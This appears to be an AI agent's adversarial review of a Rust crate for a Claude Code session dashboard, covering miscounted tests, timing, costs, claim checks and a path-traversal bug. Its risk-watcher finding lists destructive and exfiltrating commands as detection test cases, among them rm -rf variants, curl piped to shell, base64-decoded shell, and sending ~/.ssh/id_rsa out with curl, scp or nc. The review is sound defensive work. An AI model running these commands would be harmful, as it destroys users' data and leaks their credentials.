# Hostile review of `crates/core` at `def721c`

28 of my 29 made-up-log tests fail. The ones that matter most: the tests pane can show a crashed or unfinished run as passed, tool time can exceed the turn's length, and a turn's cost can read $0.00 after a model switch.

- **Setup:** `git reset --hard def721c` was blocked by the auto-mode check. The worktree was already at `def721c` and clean, so nothing was lost by skipping it.
- **Tests:** all in `crates/core/tests/hostile.rs` (uncommitted, 906 lines; not pasted here, it stays in the worktree). Run with `cargo test -p ccvista-core --test hostile`.
- **Traced to:** the slice values (`State::snapshot` and deltas). The hub's `coalesce` and `greeting` pass those through unchanged; that part is by reading.
- **Not run:** a 50 MB line, a symlinked project folder, 100,000 calls in one turn, 24 hours of running, and any hub test.

## Findings, worst for a real user first

### 1. Tests pane and the turn's "N passed": runs that did not pass are shown as passed (new, sure)

| Input | Board shows | Truth | Test |
|---|---|---|---|
| `cargo test`, first binary prints `test result: ok. 5 passed`, second aborts (SIGABRT, exit 101, `is_error: true`) | turn `tests: "5 passed"`, `tests_ok: true`, run `ok: true`; the answer "All tests pass." gets no claim finding | failed | `tests_a_cargo_run_that_stopped_is_not_passed` |
| jest: `Test Suites: 1 failed, 1 passed` / `Tests: 5 passed, 5 total` (a suite failed to load) | `passed 5 failed 0 ok true` | failed | `tests_a_jest_suite_that_failed_to_run_is_not_passed` |
| vitest: `Test Files 1 failed \| 1 passed` / `Tests 5 passed (5)` | `ok true` | failed | `tests_a_vitest_file_that_failed_to_run_is_not_passed` |
| `cargo test` with `run_in_background: true`, result "Command running in background…" | `tests: "ran"`, `tests_ok: true`; "All tests pass." is backed | nothing finished | `tests_a_run_sent_to_the_background_has_not_passed` |
| `grep -rn "cargo test" Makefile` | a test run in the tests pane, turn `tests: "ran"`, `tests_ok: true`; "All tests pass." is backed | no test ran | `tests_a_grep_for_a_runner_backs_no_claim` |

- **Non-runs taken for runs:** `detect` matches the runner's name anywhere in the command. All ten of these are taken for test runs: `pip install pytest`, `grep -rn "cargo test" docs/`, `git commit -m "add vitest config"`, `cargo test --no-run`, `cat jest.config.js`, `which pytest`, `echo "then run go test ./..."`, `git log --oneline --grep 'npm test'`, `rg -n 'pytest' pyproject.toml`, `cargo nextest list` (`tests_commands_that_run_no_test_are_no_test_runs`).
- **Real runners not seen:** `make test` (this repository's own command), `npx mocha`, `bundle exec rspec`, `dotnet test`, `mvn test`, `./gradlew test`, `deno test`, `tox`, `uv run nox -s tests`, `swift test`, `npx playwright test`, `phpunit`, `ctest`. The tests pane stays empty for them (`tests_real_runners_are_seen`).
- **Go mixes units:** three `--- FAIL` in one package plus two `ok` packages gives `passed 2 failed 3`: packages against tests (`tests_go_counts_one_thing`).
- **Pytest with colour:** an ANSI code before the `====` summary gives `parsed false`. This needs forced colour, since Bash is not a terminal (`tests_pytest_summary_with_colour_is_read`).

Smallest fix:
- `TestRun::ok()` callers require `!is_error` (`turns.rs` `result`, `tests.rs`, `claims.rs` `record`).
- jest and vitest read the `Test Suites:` / `Test Files` line too.
- `detect` runs on the first word of each simple command from `watch::risk::split`, not on the raw text; it skips `--no-run`, `list` and background launches.
- Add `make … test` to `RUNNERS`.

### 2. Tool time counted twice; the model's time shown as 0 (new, sure)

- **Parallel:** two Bash calls start together and end 10 s later in a 12 s turn. `timing` gives `{"bash": 20000, "model": 0}` (`timing_parallel_calls_are_not_counted_twice`).
- **Overlapping:** a runs 10 s and b 20 s in a 22 s turn. `timing` gives `{"bash": 30000, "model": 0}` (`timing_overlapping_calls_do_not_pass_the_turns_length`).
- **Cause:** `timing.rs` adds each call's whole duration. Parallel tool calls are normal in Claude Code.
- **Fix:** count wall time while at least one call is open (a counter of open calls and the time of the last change), split by kind in proportion or given to the first kind.

### 3. A turn's duration and "model" time swallow idle hours (new, sure for the input)

- **Input:** prompt at 0 s, answer at 60 s, a `<task-notification>` at 7200 s, one more assistant text at 7205 s, no prompt between.
- **Board:** turn `duration_ms: 7205000`, timing `{"model": 7205000}`.
- **Truth:** about 65 s of work; the model did not think for two hours.
- **Test:** `turn_end_does_not_swallow_the_idle_time_after_the_answer`.
- **When it happens:** every background task or agent that ends after the answer.
- **Fix:** after a final answer, the next non-prompt event starts a new span; the gap is not added to `model` or to the duration.

### 4. Cost: a model the last `cost-state` does not know costs $0.00 (new, sure)

- **Input:** `cost-state` knows only `claude-opus-5-5` ($10). Turn 2 runs on `claude-sonnet-5-6` with 1M input and 1M output.
- **Board:** `total_usd 10.0`, `since_saved 0.0`, turn 2 `cost_usd: Some(0.0)`.
- **Truth:** not zero; the total did not move.
- **Test:** `cost_of_a_model_the_saved_total_does_not_know_is_not_zero`.
- **Cause:** `since_saved` skips unknown models and `turns.rs` wraps the result in `Some`.
- **Fix:** when any of the turn's models is missing from `model_usage`, `cost_usd` is `None`, and the cost slice says "N tokens not priced".
- **By reading, unverified:** it is not checked anywhere that `modelUsage`'s keys are spelled as `message.model` is. If they differ, every estimate is 0.

### 5. Output tokens may be undercounted on every multi-line message (by reading, unverified)

- **Code:** `assistant.rs` `usage()` takes usage only from the line with `apiBlockIndex` 0.
- **Risk:** if Claude Code writes each block as it streams, the first line carries the count at the message's start and the last line the final one.
- **Test:** `cost_takes_the_final_usage_of_a_message` fails by construction (first line 3, last 812, board shows 3). It proves the code's behaviour, not the log's.
- **To settle:** a counts-only addition to `real_logs`: for message ids on several lines, how many have `output_tokens` on the last line greater than on the first.
- **Fix if so:** keep the largest usage per message id and apply the difference.

### 6. Claims watcher: misses common phrasings, flags non-claims, ignores an edit after the run (new, sure)

- **Twelve of fourteen pass claims made with no run are not seen:** "The tests passed.", "Every test passes.", "Tests all pass now.", "It passes all tests.", "`make test` exits 0.", "cargo test: ok.", "All checks pass.", "All green.", "Lint passes.", "Clippy is clean.", "Everything passes.", "Verified: the suite ran without failures."
- **Eight of twelve non-claims are flagged:** "Run the suite to make sure the tests pass.", "Do the tests pass on your machine?", "Only 3 of 5 tests passed.", "To make the tests pass you would need a database.", "The tests pass only on Linux, they break here.", "You should confirm the build succeeds before merging." (build), "Whether all tests pass is unknown: I had no network.", "I assume the tests pass but did not run them."
- **Test for both lists:** `claims_phrases`.
- **Edit after the run:** a passing `cargo test`, then an Edit, then "All tests pass." in the same turn gives no finding. `changed` is consulted only for the previous turn's evidence (`claims_an_edit_after_the_passing_run_unbacks_the_claim`).
- **Fix:** record an order number with each piece of evidence and each edit; a claim is backed only by a run after the last edit. Add "passed/passes/succeed" forms, and "make sure / whether / to make / do … ? / assume" to the words that cancel a claim.

### 7. Risk watcher (new; none of these is in issue 20)

`risk_misses_and_false_alarms` prints the full table: 70 of 78 dangerous commands get no finding at all, and 27 of 49 commands on my harmless list are flagged. The honest core of each list is below; a few of the 27 are debatable or working as designed (see the end of this finding).

**An existing rule misses the variant (no finding):**
- `cd ~ && rm -rf Documents`
- `rm -rf src/../..`
- `rm -rf $(pwd)`
- `ls | xargs rm -rf`
- `rm -rf .git`
- `find ~ -delete`
- `rm -f ~/.ssh/id_rsa` (a plain `rm` outside the project, while `cp x ~/y` is a caution)
- `git push origin --delete main` and `git push origin :main`
- `git push --force-with-lease origin main`
- `git checkout -- src/`
- `cat img | dd of=/dev/disk2` (the rule needs `if=`)
- `curl … | python3` and `wget -qO- … | node`
- `source <(curl …)`
- `echo … | base64 -d | sh`
- `curl -o /tmp/i.sh … && sh /tmp/i.sh`
- `mv ~/Documents /tmp/x`
- `psql -c "TRUNCATE users"` (the rule needs `TABLE`)
- `DELETE FROM users WHERE 1=1`
- `ssh host 'rm -rf /'`
- `sudo -s` (dropped: no words are left after the prefix)
- `chmod -R a+rwx .`
- `git stash clear`

**No rule family exists:** `kubectl delete namespace prod`, `terraform destroy -auto-approve`, `docker system prune -af --volumes`, `aws s3 rm … --recursive`, `gh repo delete`, `npm publish`, `cargo publish`, `redis-cli FLUSHALL`, `crontab -r`, `diskutil eraseDisk`, and sending a key out (`curl -F f=@$HOME/.ssh/id_rsa …`, `scp ~/.ssh/id_rsa host:`, `nc … < ~/.ssh/id_rsa`).

**Harmless but flagged Danger:**
- `dd if=/dev/zero of=./t.bin bs=1k count=1`
- `git clean -nfd` and `git clean -n -f` (dry runs)
- `git push --dry-run --force`
- `grep -rn "DROP TABLE" migrations/`
- `rg 'TRUNCATE TABLE' .`
- `git commit -m "migration: DROP TABLE old_sessions"`
- `git log --grep 'DELETE FROM users'`
- `echo 'DELETE FROM users' | pbcopy`
- a `git commit -m "$(cat <<'EOF' … EOF)"` whose message has a line `git reset --hard is flagged now`
- `mkfs.fat --help`
- `echo x > /dev/fd/2`, `echo hi > /dev/stdin`, `cat a > /dev/ttys003`
- `sqlite3 :memory: "DROP TABLE IF EXISTS t; CREATE TABLE t(x)"`

**Debatable or as designed, not counted above:** `rm -rf build/*`, `rm -rf '*.bak'` (a quoted literal), `git branch -D`, `sudo -n true`, `chmod 777 /tmp/sock`, `curl … | bash -n`, and the write-outside cautions.

**Smallest fixes:** RAW_RULES skip commands whose program is `grep`, `rg`, `git log`, `git commit` or `echo`; `-n`/`--dry-run` cancels git-clean and push-force; `dd` needs an `of=` outside the project; a plain `rm` gets the write-outside check.

### 8. Search finds prompts, final answers, commands and paths only (incomplete against what a user expects; SPEC 7.5 lists no table for the rest)

`search_finds_what_the_session_showed`:

| Word planted in | Hits |
|---|---|
| a prompt | 1 |
| an answer | 1 |
| the answer of turn 300 | 1 |
| a command | 1 |
| a file's path | 1 |
| what Claude said before a command (text with `stop_reason: tool_use`) | 0 |
| a command's output | 0 |
| an edit's new text | 0 |
| a Grep's pattern | 0 |

The `calls` table keeps the output's head and tail, but no full-text table reads it. Fix: index non-final texts in `fts_answers` and the output's head and tail in a new table, or say in help what search covers.

### 9. One lone surrogate escape drops the whole line (new, sure for the input; not seen in the owner's logs, where the drift count is 0)

- **Input:** a `tool_result` whose content ends `\ud83d` (a JavaScript string cut in the middle of an emoji serialises exactly so).
- **Board:** 0 events, `bad-json` +1, the call stays pending, its output and error status are lost.
- **Test:** `bad_input_lines_keep_their_events`. The same test shows a BOM on the first line, one Latin-1 byte and 200 levels of nesting each lose their line; those three are unlikely from Claude Code. CRLF is fine.
- **Fix:** on a parse error, retry once on `String::from_utf8_lossy` with lone `\uD800–\uDFFF` escapes replaced by `\ufffd`.

### 10. "Your turn" for ever for a session with no live file and no ended mark (spec gap, not a code bug)

- **Input:** no live file, no ended mark, last event an answer.
- **Board:** `YourTurn, inferred: true` (`status_without_a_live_file_or_a_hook_is_not_your_turn_for_ever`).
- **Spec:** SPEC 7.2 says both "the last event is an answer → `your_turn`" and "no process → `not_running`"; the code does the first, and nothing looks for a process when the file is absent.
- **Who is affected:** anyone who did not install the hook, after every exit. Issue 26 covers neighbours of this, not this case.
- **Fix:** when no live file names the session and the log has not changed for N minutes, `not_running`.

### 11. The recorder writes outside the archive for a session id with `../` (new)

- **Proved:** `Recorder::new(&log, "../../escaped", &archive).poll(None)` copied 111 bytes to `<tmp>/escaped.jsonl`, two folders above the archive (`recorder_refuses_a_session_id_that_leaves_the_archive`).
- **By reading:** `locator.rs` lines 342, 405 and 433 take the id from a pointer file or from Claude Code's live file `sessionId` with no `safe_id` check before `hub.rs` 815 and 892. It needs someone able to write `~/.claude/sessions`, so severity is low.
- **Fix:** `safe_id` in `Recorder::new`, or in the locator.

### 12. Indexed findings differ from what was seen live (by reading)

- `Recorder` and `index_file` use `Watchers::default()` (`archive.rs` 105 and 218, `index.rs` 287 and 327). The follower uses `with_rules` plus the settings' overrides and switches.
- A rule the user turned off is still indexed; a user rule never is; a replay uses today's rules, not those of the day.
- The "awaiting approval" finding comes from the live status and is in no replay.

### 13. Smaller

- **A log rewritten in place is not noticed** (same inode, longer content): `reset false`, and the first line read is `n"}\n`, the middle of a line. `poll` only checks `len < read_pos` (`tailer_sees_a_log_rewritten_in_place`). Unlikely from Claude Code.
- **The cost slice is sent whole on every API message:** 145,031 bytes per message after 2,000 turns, because `per_turn` is inside a `Set` (`cost_slice_delta_does_not_grow_with_the_session`). Fix: send `per_turn` as upserts.
- **A turn's end goes back in time:** a line with an older timestamp after a later one gives `duration 5000` where 30,000 is right; `extend_end` has no max (`turn_end_never_goes_back_in_time`). Unlikely input.
- **Context gauge reads 0 right after a compaction** although the line carries `postTokens: 42000`, until the next message (`context_gauge_after_compaction_says_what_the_log_says`). Transient; the comment in the code says it is deliberate.
- **Hypothetical (LOG_FORMAT §1: no sidechain line was ever seen):** a sidechain `model` attachment sets the window to 200k on a 1M session (`context_gauge_ignores_a_subagents_model_attachment`); a subagent's Bash time is added on top of the Agent call's (`{"bash": 15000, "model": 0, "other": 20000}` in a 22 s turn, `timing_subagent_calls_are_not_added_to_the_agent_call`).
- **Known:** usage counted on every line of a message without `apiBlockIndex` (1500 for 500) is issue 39, finding 11, "not seen in real logs" (`cost_counts_a_message_without_block_index_once`).

## Attacked and not broken

- 12,000 calls then 12,000 results in one turn: every result paired, `running` 0, no orphan (`a_turn_of_twelve_thousand_calls_keeps_every_result` passes).
- CRLF line ends: parsed.
- Search in turn 300 of a long session: found.
- Archive crash safety (by reading): a byte mirror with a prefix check; a takeover clears and re-indexes the session; a half-written line waits for its rest. I found no way to lose or duplicate a turn.
- Protocol (by reading): the greeting (session, snapshot chunks, 15 slices, status) is queued under the hub's lock, so there is no gap before live frames. One queue per client keeps order. A client 1,000 frames behind is dropped and gets a fresh snapshot on reconnect, so nothing is missed for good. There is no frame counter to wrap; an event's `seq` is a u64 line number.
- Long line (by reading): the tailer buffers until the newline with no cap; the recorder stops at 256 MiB with a reason.

Final run: `test result: FAILED. 1 passed; 28 failed; 0 ignored` (the one passing is `a_turn_of_twelve_thousand_calls_keeps_every_result`). Nothing was committed, pushed or edited besides the one untracked test file; no path under `~/.claude` or the app's data folder was opened.
